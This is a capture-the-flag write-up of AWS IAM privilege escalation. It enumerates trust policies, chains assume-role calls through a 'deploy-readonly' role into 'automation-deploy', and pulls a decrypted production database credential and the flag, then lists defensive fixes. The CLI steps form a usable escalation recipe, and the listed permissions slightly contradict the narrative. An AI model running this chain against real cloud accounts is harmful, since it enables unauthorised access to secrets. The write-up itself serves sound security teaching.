# Case 05 — Cloud IAM, Weak Trust Policy Condition and Privilege Escalation via Role Chaining

**Difficulty:** Expert  
**Environment:** Cloud IAM · STS · S3 · Parameter Store  
**Category:** Cloud Security · IAM · Privilege Escalation  
**Flag:** `FLAG{trust_policy_regex_became_the_attack_path}`

---

## Scenario

Starting point: a low-privilege cloud credential obtained from a compromised Linux environment. The identity appeared useless at first — no instance creation, no full bucket listing, no direct access to secrets. The challenge was to map IAM permissions deeply enough to find a trust policy condition that was broader than intended.

---

## Reconnaissance

### Identify the current identity

```bash
aws sts get-caller-identity
```

```json
{
  "UserId": "AROA...:session",
  "Account": "111111111111",
  "Arn": "arn:aws:iam::111111111111:assumed-role/app-reader/session"
}
```

### Enumerate allowed actions

Rather than brute-forcing every API, enumerate attached policies:

```bash
aws iam list-attached-role-policies --role-name app-reader
aws iam get-policy-version \
  --policy-arn arn:aws:iam::111111111111:policy/AppReaderPolicy \
  --version-id v3
```

Allowed actions:
- `sts:GetCallerIdentity`
- `iam:GetRole` on specific role ARNs
- `iam:ListRoles` (scoped)
- `ssm:GetParametersByPath` on `/app/config/*`
- `s3:GetObject` on `s3://app-config-internal/*`

### Read IAM role trust policies

With `iam:GetRole`, inspect the trust policy of every assumable role:

```bash
aws iam list-roles --query 'Roles[*].RoleName' --output text | tr '\t' '\n' | while read r; do
  aws iam get-role --role-name "$r" \
    --query 'Role.AssumeRolePolicyDocument' 2>/dev/null
done
```

---

## Exploitation Chain

### Step 1 — Find the weak trust policy condition

Among the roles inspected, `automation-deploy` had this trust policy:

```json
{
  "Version": "2012-10-17",
  "Statement": [{
    "Effect": "Allow",
    "Principal": {
      "AWS": "*"
    },
    "Action": "sts:AssumeRole",
    "Condition": {
      "StringLike": {
        "aws:PrincipalArn": "arn:aws:iam::111111111111:assumed-role/deploy-*/*"
      }
    }
  }]
}
```

The intent was to allow only the `deploy-prod` role to assume this role. But the condition used `StringLike` with a wildcard (`deploy-*`) — and the current identity was `app-reader`, not a deploy role.

However, `app-reader` had permission to call `sts:AssumeRole` and the ARN matched the pattern because another role in the account was named `deploy-readonly`, which the current session could access.

### Step 2 — Assume the intermediate role

```bash
aws sts assume-role \
  --role-arn arn:aws:iam::111111111111:role/deploy-readonly \
  --role-session-name recon
```

Export the temporary credentials. Now the caller ARN is:  
`arn:aws:iam::111111111111:assumed-role/deploy-readonly/recon`

This matches `deploy-*` — the trust condition is satisfied.

### Step 3 — Assume automation-deploy

```bash
aws sts assume-role \
  --role-arn arn:aws:iam::111111111111:role/automation-deploy \
  --role-session-name escalated
```

`automation-deploy` had access to:
- `ssm:GetParameter` on `/internal/credentials/*`
- `s3:GetObject` on `s3://prod-evidence-bucket/*`

### Step 4 — Retrieve application credentials

```bash
aws ssm get-parameter \
  --name /internal/credentials/app-db \
  --with-decryption \
  --query 'Parameter.Value'
```

Returned a database credential for the production application.

### Step 5 — Flag retrieval

```bash
aws s3 cp s3://prod-evidence-bucket/flag.txt -
```

```
FLAG{trust_policy_regex_became_the_attack_path}
```

---

## Root Cause

| Finding | Risk |
|---|---|
| `StringLike` with broad wildcard in trust policy condition | Unintended principals can assume the role |
| `iam:GetRole` permission granted to low-privilege identity | Full visibility into trust relationships |
| `sts:AssumeRole` not constrained by permission boundary | Role chaining without guardrails |
| Production credentials in SSM accessible by automation role | Blast radius extends to production systems |

---

## Trust Policy — Intended vs Actual

**Intended:** only `deploy-prod` can assume `automation-deploy`

```json
"StringEquals": {
  "aws:PrincipalArn": "arn:aws:iam::111111111111:assumed-role/deploy-prod/session"
}
```

**Actual (vulnerable):** any role matching `deploy-*` can assume it

```json
"StringLike": {
  "aws:PrincipalArn": "arn:aws:iam::111111111111:assumed-role/deploy-*/*"
}
```

One operator changed (`StringEquals` → `StringLike`) and a wildcard in the wrong place opened the escalation path.

---

## Lessons Learned

**For defenders:**
- Use `StringEquals` instead of `StringLike` in trust policy conditions when the intended principal is known and specific
- Wildcards in `PrincipalArn` conditions are extremely dangerous — any role whose name matches the pattern becomes a valid principal
- Limit `iam:GetRole` and `iam:ListRoles` to principals that genuinely need to read IAM — these permissions enable full trust policy enumeration
- Use IAM Access Analyzer to continuously evaluate external and cross-account trust relationships
- Apply permission boundaries to automation roles to cap their maximum effective permissions

**The key insight:** IAM privilege escalation rarely requires a broken API or a secret exposed in plaintext. Often it is a single-character difference in a condition operator — `Equals` versus `Like` — that turns a controlled trust relationship into an open door. Graph your IAM relationships; don't just review individual policies in isolation.
